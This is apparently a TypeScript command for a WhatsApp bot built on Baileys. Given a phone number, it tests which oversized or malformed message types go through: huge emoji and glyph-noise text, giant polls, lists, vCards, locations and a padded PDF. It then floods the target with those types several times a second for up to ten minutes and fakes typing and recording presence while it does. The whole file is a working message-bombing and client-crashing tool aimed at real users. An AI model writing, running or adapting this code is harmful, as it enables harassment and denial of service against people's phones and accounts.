export const command = ['traba', 'bomba'];
export const category = 'tools';
export const description = 'Detecta qué tipos soporta tu Baileys y satura con los que funcionan.';
export const owner = true;

const dormir = (ms: number) => new Promise<void>((r) => setTimeout(r, ms));
const jobs = new Map<string, boolean>();

const PNG = Buffer.from(
    'iVBORw0KGgoAAAANSUhEUgAAAAEAAAABCAYAAAAfFcSJAAAADUlEQVR42mP8z8BQDwAEhQGAhKmMIQAAAABJRU5ErkJggg==',
    'base64'
);
const RUIDO = '𐀪͜⛧💀⚡🫠🌊🪷ꨄ︎';

const texto = (b = 60000) => { let s = '💥 '; while (s.length < b) s += RUIDO + '\n'; return s; };

function poll(k: 'values' | 'options') {
    const lista = Array.from({ length: 220 }, (_, i) => `${i} ${'▓'.repeat(70)}`);
    const name = `Encuesta ${Date.now()} ` + '𝔁'.repeat(2000);
    return k === 'values'
        ? { poll: { name, values: lista, selectableCount: 1 } }
        : { poll: { name, options: lista.map((n) => ({ name: n })), selectableCount: 1 } };
}

function vectores(base: any): Record<string, () => any> {
    return {
        text: () => ({ text: texto() }),
        poll: () => poll('values'),
        pollV: () => poll('options'),
        doc: () => ({
            document: Buffer.from('%PDF-1.4\n' + '%'.repeat(4000) + '\n%%EOF'),
            fileName: 'a'.repeat(900) + '.pdf',
            mimetype: 'application/pdf',
            caption: 'c'.repeat(2500),
        }),
        card: () => ({ contacts: {
            displayName: 'C'.repeat(600),
            contacts: [{ vcard: 'BEGIN:VCARD\nVERSION:3.0\nFN:' + 'A'.repeat(7000) + '\nTEL;type=CELL:+5215512345678\nEND:VCARD' }],
        } }),
        loc: () => ({ location: { degreesLatitude: 19.4326, degreesLongitude: -99.1332, name: 'N'.repeat(4000), address: 'D'.repeat(4000) } }),
        list: () => ({ list: {
            title: 't', buttonText: 'b',
            sections: [{ title: 's', rows: Array.from({ length: 140 }, (_, i) => ({ title: `r${i} ${'▒'.repeat(40)}`, description: 'd'.repeat(300), rowId: String(i) })) }],
        } }),
        img: () => ({ image: PNG, caption: 'i'.repeat(2000) }),
        react: () => ({ react: { text: '💀', key: base.key } }),
        edit: () => ({ text: texto(30000), edit: base.key }),
    };
}

export default async function (sock: any, msg: any, extra: any) {
    const args: string[] = extra?.args ?? [];

    if (args[0] === 'stop') {
        for (const k of jobs.keys()) jobs.set(k, false);
        return msg.reply('🛑');
    }

    const num = (args[0] || '').replace(/\D/g, '');
    if (num.length < 8) return msg.reply('Uso: .traba 5215512345678 [segundos]');

    const jid = `${num}@s.whatsapp.net`;
    const seg = Math.min(Number(args[1]) || 60, 600);

    let base: any;
    try {
        base = await sock.sendMessage(jid, { text: '💥' });
    } catch (e: any) {
        return msg.reply(`❌ no tiene WhatsApp: ${e?.message || e}`);
    }

    const v = vectores(base);
    await msg.reply(`🔎 probando ${Object.keys(v).length} tipos en ${jid}...`);

    const ok: string[] = [], mal: string[] = [];
    for (const [k, f] of Object.entries(v)) {
        try {
            await sock.sendMessage(jid, f());
            ok.push(k);
        } catch (e: any) {
            mal.push(`${k}: ${String(e?.message || e).slice(0, 50)}`);
        }
        await dormir(600);
    }

    await msg.reply(
        `✅ sirven: ${ok.join(', ') || 'ninguno'}\n` +
        `❌ fallan: ${mal.join(' | ') || 'ninguno'}\n` +
        (ok.length ? `▶️ saturando ${seg}s con los válidos` : '⚠️ nada sirve, mándame este reporte')
    );
    if (!ok.length) return;

    jobs.set(jid, true);
    sock.presenceSubscribe?.(jid).catch(() => {});

    const fin = Date.now() + seg * 1000;
    let n = 0;

    while (Date.now() < fin && jobs.get(jid)) {
        for (let i = 0; i < 6; i++) {
            const k = ok[(Math.random() * ok.length) | 0];
            sock.sendMessage(jid, v[k]()).then(() => n++).catch(() => {});
        }
        sock.sendPresenceUpdate?.(n % 2 ? 'composing' : 'recording', jid).catch(() => {});
        await dormir(200);
    }

    jobs.delete(jid);
    await sock.sendMessage(msg.from, { text: `🏁 ${n} envíos · vectores: ${ok.join(', ')}` }).catch(() => {});
}
